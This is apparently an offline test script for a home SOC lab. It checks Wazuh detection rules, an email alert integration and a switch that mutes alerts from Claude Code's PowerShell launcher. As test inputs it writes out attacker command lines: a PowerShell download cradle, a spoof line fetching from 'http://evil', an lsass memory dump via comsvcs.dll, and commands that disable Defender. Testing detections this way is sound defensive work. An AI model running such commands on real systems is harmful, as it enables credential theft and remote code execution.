"""Offline checks for the Home SOC Lab repo. Run:  python tests/check_repo.py

* every XML config parses (Wazuh rule files have several roots, so they are
  wrapped in a dummy root first)
* rule IDs are unique and inside 100500-100599
* every pcre2 pattern in the rules compiles (Python re is close enough to
  catch typos)
* the email integration builds an alert email, sends it to a fake SMTP
  server, throttles a repeat, spools digest entries and flushes the digest

Uses only the standard library; writes nothing outside a temp folder.
"""

import importlib.util
import json
import os
import re
import smtplib
import sys
import tempfile
import xml.etree.ElementTree as ET
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
failures = []


def check(cond, msg):
    print(("ok   " if cond else "FAIL ") + msg)
    if not cond:
        failures.append(msg)


# ------------------------------------------------------------------ XML files
def parse_multi_root(path):
    text = path.read_text(encoding="utf-8")
    return ET.fromstring(f"<root>{text}</root>")


for rel in ["wazuh/rules/local_rules.xml", "wazuh/shared/default/agent.conf",
            "wazuh/manager/ossec-integrations.xml", "endpoint/sysmon/sysmonconfig.xml"]:
    try:
        parse_multi_root(ROOT / rel)
        check(True, f"{rel} is well-formed XML")
    except ET.ParseError as exc:
        check(False, f"{rel} XML error: {exc}")

rules = parse_multi_root(ROOT / "wazuh/rules/local_rules.xml").iter("rule")
ids, seen_ids = [], set()
for rule in rules:
    rid = int(rule.get("id"))
    ids.append(rid)
    for parent in rule.iter("if_sid"):
        for p in re.split(r"[,\s]+", parent.text.strip()):
            if p.startswith("1005"):
                check(int(p) in seen_ids, f"rule {rid}: parent {p} is defined before it")
    seen_ids.add(rid)
    for field in rule.iter("field"):
        if field.get("type") == "pcre2":

            try:
                re.compile(field.text)
            except re.error as exc:
                check(False, f"rule {rid} field {field.get('name')} regex: {exc}")
check(len(ids) == len(set(ids)), f"{len(ids)} rule IDs are unique")
check(all(100500 <= i <= 100599 for i in ids), "rule IDs are in 100500-100599")

# Regex behaviour spot checks (same patterns as the rules)
by_id = {int(r.get("id")): r for r in parse_multi_root(ROOT / "wazuh/rules/local_rules.xml").iter("rule")}


def matches(rid, field, value):
    for f in by_id[rid].iter("field"):
        if f.get("name") == field:
            hit = re.search(f.text, value) is not None
            return (not hit) if f.get("negate") == "yes" else hit
    raise KeyError(field)


check(matches(100501, "win.eventdata.commandLine", "powershell.exe -enc ZQBjAGgAbwAgAHQAZQBzAHQA"), "100501 matches -enc")
check(matches(100501, "win.eventdata.commandLine", "powershell -EncodedCommand ZQBjAGgAbwAgAHQAZQBzAHQA"), "100501 matches -EncodedCommand")
check(not matches(100501, "win.eventdata.commandLine", "powershell -ExecutionPolicy Bypass -File x.ps1"), "100501 ignores -ExecutionPolicy")
check(matches(100502, "win.eventdata.commandLine", "powershell IEX (New-Object Net.WebClient).DownloadString('http://x')"), "100502 matches download cradle")
check(matches(100504, "win.eventdata.commandLine", "powershell -w hidden -c calc"), "100504 matches -w hidden")
check(not matches(100504, "win.eventdata.commandLine", "powershell -NoProfile -Command Get-Date"), "100504 ignores plain command")
check(matches(100521, "win.eventdata.commandLine", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full"), "100521 matches comsvcs MiniDump")
check(matches(100532, "win.eventdata.commandLine", r"powershell Add-MpPreference -ExclusionPath C:\evil"), "100532 matches Defender exclusion")
check(matches(100534, "win.eventdata.commandLine", "powershell -c Set-MpPreference -DisableRealtimeMonitoring $true"), "100534 matches Defender disable from PowerShell")
check("100506" in by_id[100501].find("if_sid").text and "92032" in by_id[100506].find("if_sid").text, "100501 also chains under 100506 (PowerShell claimed first by built-ins such as 92032 cmd /c)")
check(matches(100540,"win.eventdata.details", r"C:\Users\bob\AppData\Roaming\up.exe"), "100540 matches AppData autorun")
check(matches(100543, "win.eventdata.commandLine", r'schtasks /create /tn x /tr "powershell -c calc" /sc onlogon'), "100543 matches powershell task")
check(not matches(100520, "win.eventdata.sourceImage", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"), "100520 excludes Defender")
check(matches(100520, "win.eventdata.sourceImage", r"C:\Users\bob\Downloads\mimikatz.exe"), "100520 flags unknown process")
check(matches(100550, "win.eventdata.targetFilename", r"C:\\Users\\Boaz\\AppData\\Local\\Temp\\__PSScriptPolicyTest_ab12cd34.x1y.ps1"), "100550 matches the PowerShell policy test file")
check(not matches(100550, "win.eventdata.targetFilename", r"C:\Users\Boaz\AppData\Local\Temp\evil.ps1"), "100550 does not silence other Temp files")
# Wazuh's eventchannel decoder doubles backslashes; rules must match both forms.
check(matches(100520, "win.eventdata.targetImage", r"C:\\Windows\\System32\\lsass.exe"), "100520 matches doubled backslashes")
check(not matches(100520, "win.eventdata.sourceImage", r"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"), "100520 exclusion works with doubled backslashes")
check(matches(100533, "win.eventdata.targetObject", r"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware"), "100533 matches doubled backslashes")

# ------------------------------------------------------------ email integration
spec = importlib.util.spec_from_file_location("custom_email", ROOT / "wazuh/integrations/custom-email.py")
ce = importlib.util.module_from_spec(spec)
spec.loader.exec_module(ce)

tmp = tempfile.mkdtemp(prefix="homesoc-")
ce.STATE_DIR = os.path.join(tmp, "state")
ce.LOG_FILE = os.path.join(tmp, "integrations.log")
cfg = {"EMAIL_USER": "lab@example.com", "EMAIL_PASS": "x", "EMAIL_TO": "me@example.com",
       "SMTP_HOST": "smtp.example.com", "SMTP_PORT": "587", "ALERT_TIMEZONE": "Asia/Jerusalem",
       "DASHBOARD_URL": "https://10.0.0.1", "THROTTLE_SECONDS": "300"}

msg = ce.build_alert_email(ce.SAMPLE_ALERT, cfg)
text = msg.get_body(("plain",)).get_content()
html = msg.get_body(("html",)).get_content()
check(msg["Subject"] == "[High] Encoded PowerShell command on REXY", f"subject: {msg['Subject']}")
check("echo test" in text and "echo test" in html, "encoded command is decoded in the email")
check("15:00:00" in text, "time shown in local time zone (13:00 UTC -> 15:00 Jerusalem)")
check("attack.mitre.org/techniques/T1059/001/" in html, "MITRE link in HTML")
check("What to do" in html and "WHAT TO DO" in text, "next-step guidance included")

evil = json.loads(json.dumps(ce.SAMPLE_ALERT))
evil["data"]["win"]["eventdata"]["commandLine"] = "<script>alert(1)</script>"
check("<script>" not in ce.build_alert_email(evil, cfg).get_body(("html",)).get_content(), "HTML is escaped")

sent = []


class FakeSMTP:
    def __init__(self, *a, **k): pass
    def __enter__(self): return self
    def __exit__(self, *a): pass
    def starttls(self, context=None): check(context is not None, "STARTTLS uses a verified TLS context")
    def login(self, u, p): pass
    def send_message(self, m): sent.append(m)


alert_file = os.path.join(tmp, "alert.json")
with open(alert_file, "w") as fh:
    json.dump(ce.SAMPLE_ALERT, fh)

with mock.patch.object(smtplib, "SMTP", FakeSMTP), mock.patch.object(ce, "load_env", lambda: dict(cfg)):
    ce.main(["x", alert_file, "", ""])
    ce.main(["x", alert_file, "", ""])  # same rule/agent within 300 s -> throttled
    check(len(sent) == 1, "repeat alert within throttle window is not re-emailed")

    plain = json.loads(json.dumps(ce.SAMPLE_ALERT))
    plain["rule"].update(id="100500", level=3, description="PowerShell started")
    with open(alert_file, "w") as fh:
        json.dump(plain, fh)

    # A spool left over from a previous day is flushed by the next digest call, once.
    os.makedirs(ce.STATE_DIR, exist_ok=True)
    with open(os.path.join(ce.STATE_DIR, "digest-2020-01-01.jsonl"), "w") as fh:
        fh.write(json.dumps({"time": "2020-01-01T09:00:00+02:00", "agent": "REXY", "rule_id": "100500",
                             "command": "powershell.exe", "parent": r"C:\Windows\explorer.exe"}) + "\n")
    for _ in range(3):
        ce.main(["x", alert_file, "", "", "--digest"])
    old = [m for m in sent if m["Subject"] == "[Digest] 1 low-priority events on 2020-01-01"]
    check(len(old) == 1, "previous day's digest sent exactly once")
    check(not any("2020-01-01" in n for n in os.listdir(ce.STATE_DIR)), "previous day's spool removed")

    # Today's spool (1 throttled high alert + 3 PowerShell launches) is sent by the cron flush.
    before = len(sent)
    ce.main(["x", "--flush-digest", "--all"])
    today = sent[before:]
    check(len(today) == 1 and today[0]["Subject"].startswith("[Digest] 4 low-priority events"),
          f"cron flush sends today's digest with 4 events ({[m['Subject'] for m in today]})")
    if today:
        body = today[0].get_body(("plain",)).get_content()
        check("held back by the throttle" in body, "digest mentions throttled alerts")
        check("3x" in body, "identical commands are grouped (3x)")
    leftover = [n for n in os.listdir(ce.STATE_DIR) if n.startswith("digest-")]
    check(leftover == [], f"digest spool cleared after sending ({leftover})")

# QUIET_CLAUDE_TOOLING toggle
tool_alert = json.loads(json.dumps(ce.SAMPLE_ALERT))
tool_alert["rule"].update(id="100504", level=10)
LAUNCHER = ('"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"  -NoProfile -NonInteractive '
            '-ExecutionPolicy Bypass -Command "$__claudeCodeScript = $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT; '
            '$env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT = $null; Invoke-Expression -Command $__claudeCodeScript"')
tool_alert["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER
check(ce.is_claude_tooling(tool_alert), "Claude tooling launch is recognised")
doubled = json.loads(json.dumps(tool_alert))
doubled["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER.replace("\\", "\\\\").replace('"', '\\"')
check(ce.is_claude_tooling(doubled), "Claude launcher recognised with Wazuh's doubled backslashes")
check(not ce.is_claude_tooling(ce.SAMPLE_ALERT), "ordinary alert is not treated as Claude tooling")
spoof = json.loads(json.dumps(tool_alert))
spoof["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER + " ; IEX (iwr http://evil)"
check(not ce.is_claude_tooling(spoof), "launcher text plus extra commands is NOT quietened")
high = json.loads(json.dumps(tool_alert))
high["rule"].update(id="100501", level=12)
check(not ce.is_claude_tooling(high), "level 12 / other rules are never quietened")
sb = json.loads(json.dumps(tool_alert))
sb["rule"].update(id="91809", level=10)
sb["data"]["win"]["eventdata"] = {"scriptBlockText": "IEX $x; trap{exit 1};$env:PSModulePath=$PSHOME+'/Modules';$env:PATH=$PSHOME;"}
check(not ce.is_claude_tooling(sb), "script block that only contains the wrapper text later is NOT quietened")
check(ce.quiet_enabled({"QUIET_CLAUDE_TOOLING": str(int(__import__("time").time()) + 600)}), "quiet with future expiry is on")
check(not ce.quiet_enabled({"QUIET_CLAUDE_TOOLING": "1600000000"}), "quiet with past expiry is off")
with open(alert_file, "w") as fh:
    json.dump(tool_alert, fh)
for quiet, expect_mail in (("true", False), ("false", True)):
    sent.clear()
    ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-q-")
    with mock.patch.object(smtplib, "SMTP", FakeSMTP), \
            mock.patch.object(ce, "load_env", lambda q=quiet: dict(cfg, QUIET_CLAUDE_TOOLING=q)):
        ce.main(["x", alert_file, "", ""])
    check(bool(sent) == expect_mail, f"QUIET_CLAUDE_TOOLING={quiet}: emailed={bool(sent)}")
    if quiet == "true":
        spooled = [n for n in os.listdir(ce.STATE_DIR) if n.startswith("digest-")]
        check(len(spooled) == 1, "quietened alert is kept for the digest")

print()
if failures:
    print(f"{len(failures)} check(s) failed")
    sys.exit(1)
print("All checks passed")
